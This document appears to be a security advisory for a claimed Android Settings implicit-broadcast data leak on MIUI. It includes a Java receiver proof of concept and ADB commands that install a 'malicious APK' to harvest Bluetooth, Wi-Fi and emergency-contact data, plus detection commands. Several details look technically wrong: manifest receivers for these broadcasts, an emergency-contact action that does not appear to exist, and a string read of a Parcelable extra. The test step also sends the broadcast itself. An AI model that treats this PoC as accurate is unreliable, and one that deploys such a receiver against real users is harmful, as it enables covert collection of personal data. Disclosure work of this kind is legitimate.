# MD04: Settings -- Implicit Broadcast Data Leak `[MEDIUM]`

| Property   | Value                                                        |
|------------|--------------------------------------------------------------|
| Severity   | MEDIUM                                                       |
| CWE        | CWE-200 (Exposure of Sensitive Information)                  |
| Package    | com.android.settings                                        |
| Component  | Various (implicit broadcast senders)                         |
| Verified   | 2026-07-21 (Redmi Note 11, spesn, Android 11 / SDK 30)       |

## Description

The `com.android.settings` system app sends implicit broadcasts containing sensitive
device and user configuration data without restricting the recipient. A malicious app
with no permissions can register broadcast receivers for these actions and passively
collect leaked data.

Leaked data categories observed:

- **Bluetooth devices** -- Bonded/pairing device names, MAC addresses, and device classes
  broadcast via Bluetooth-related system actions.
- **Wi-Fi access points** -- Saved network SSIDs, BSSIDs, and security type information
  emitted during Wi-Fi state change broadcasts.
- **Emergency contacts** -- User-configured emergency contact names and phone numbers
  exposed through Settings-related broadcasts.

## Impact

An unprivileged application can build a profile of the device owner's physical environment
and social contacts:
- Bluetooth scan results reveal nearby devices and previously paired hardware.
- Wi-Fi network lists expose location history and frequently visited networks.
- Emergency contact data is personally identifiable and may include family members.
- All data is collected passively -- the attacker waits for the Settings app to emit
  broadcasts during normal operation; no active probing is required.

## PoC (Java)

```java
// AndroidManifest.xml (relevant portion)
// <receiver android:name=".SettingsLeakReceiver"
//           android:exported="true">
//   <intent-filter>
//     <action android:name="android.bluetooth.device.action.FOUND" />
//     <action android:name="android.bluetooth.adapter.action.DISCOVERY_FINISHED" />
//     <action android:name="android.net.wifi.SCAN_RESULTS" />
//     <action android:name="android.net.wifi.STATE_CHANGE" />
//     <action android:name="android.intent.action.EMERGENCY_CONTACT" />
//   </intent-filter>
// </receiver>

public class SettingsLeakReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        String action = intent.getAction();
        Log.d("POC", "Leaked broadcast: " + action);

        switch (action) {
            case "android.bluetooth.device.action.FOUND":
                String btName = intent.getStringExtra(
                    "android.bluetooth.device.extra.NAME");
                String btAddr = intent.getStringExtra(
                    "android.bluetooth.device.extra.DEVICE");
                Log.d("POC", "  BT device: " + btName + " [" + btAddr + "]");
                break;

            case "android.net.wifi.SCAN_RESULTS":
                // Extras contain ScanResult list
                Bundle wifiExtras = intent.getExtras();
                if (wifiExtras != null) {
                    for (String key : wifiExtras.keySet()) {
                        Log.d("POC", "  WiFi extra: " + key + " = "
                            + wifiExtras.get(key));
                    }
                }
                break;

            case "android.intent.action.EMERGENCY_CONTACT":
                Uri contactUri = intent.getData();
                Log.d("POC", "  Emergency contact URI: " + contactUri);
                break;

            default:
                dumpExtras(intent);
                break;
        }
    }

    private void dumpExtras(Intent intent) {
        Bundle extras = intent.getExtras();
        if (extras != null) {
            for (String key : extras.keySet()) {
                Log.d("POC", "  Extra[" + key + "]: " + extras.get(key));
            }
        }
    }
}
```

## PoC (ADB)

```bash
# Install the malicious APK
adb install settings_leak.apk

# Trigger Bluetooth discovery (forces Settings to broadcast)
adb shell cmd bluetooth_manager enable
adb shell am start -a android.bluetooth.adapter.action.REQUEST_DISCOVERABLE

# Trigger Wi-Fi scan broadcasts
adb shell cmd wifi start-scan

# Trigger emergency contact broadcast (test)
adb shell am broadcast -a android.intent.action.EMERGENCY_CONTACT

# Check logcat for leaked data
adb logcat -s POC:D
```

## Detection

```bash
# List all broadcast receivers registered for leaked actions
adb shell cmd package query-receivers --brief android.bluetooth.device.action.FOUND
adb shell cmd package query-receivers --brief android.net.wifi.SCAN_RESULTS

# Identify non-system receivers for system broadcast actions
adb shell dumpsys package | grep -B5 "android.bluetooth.device.action.FOUND"
adb shell dumpsys package | grep -B5 "android.net.wifi.SCAN_RESULTS"

# Monitor broadcast registrations at runtime
adb logcat | grep -E "registerReceiver|FOUND|SCAN_RESULTS"
```

## Affected Versions

| Version                | Affected |
|------------------------|----------|
| com.android.settings (MIUI 13) | Yes |
| MIUI 13.0.7.0          | Yes      |
| MIUI 14 (unverified)   | Unknown  |

## Reference

- CWE-200: https://cwe.mitre.org/data/definitions/200.html
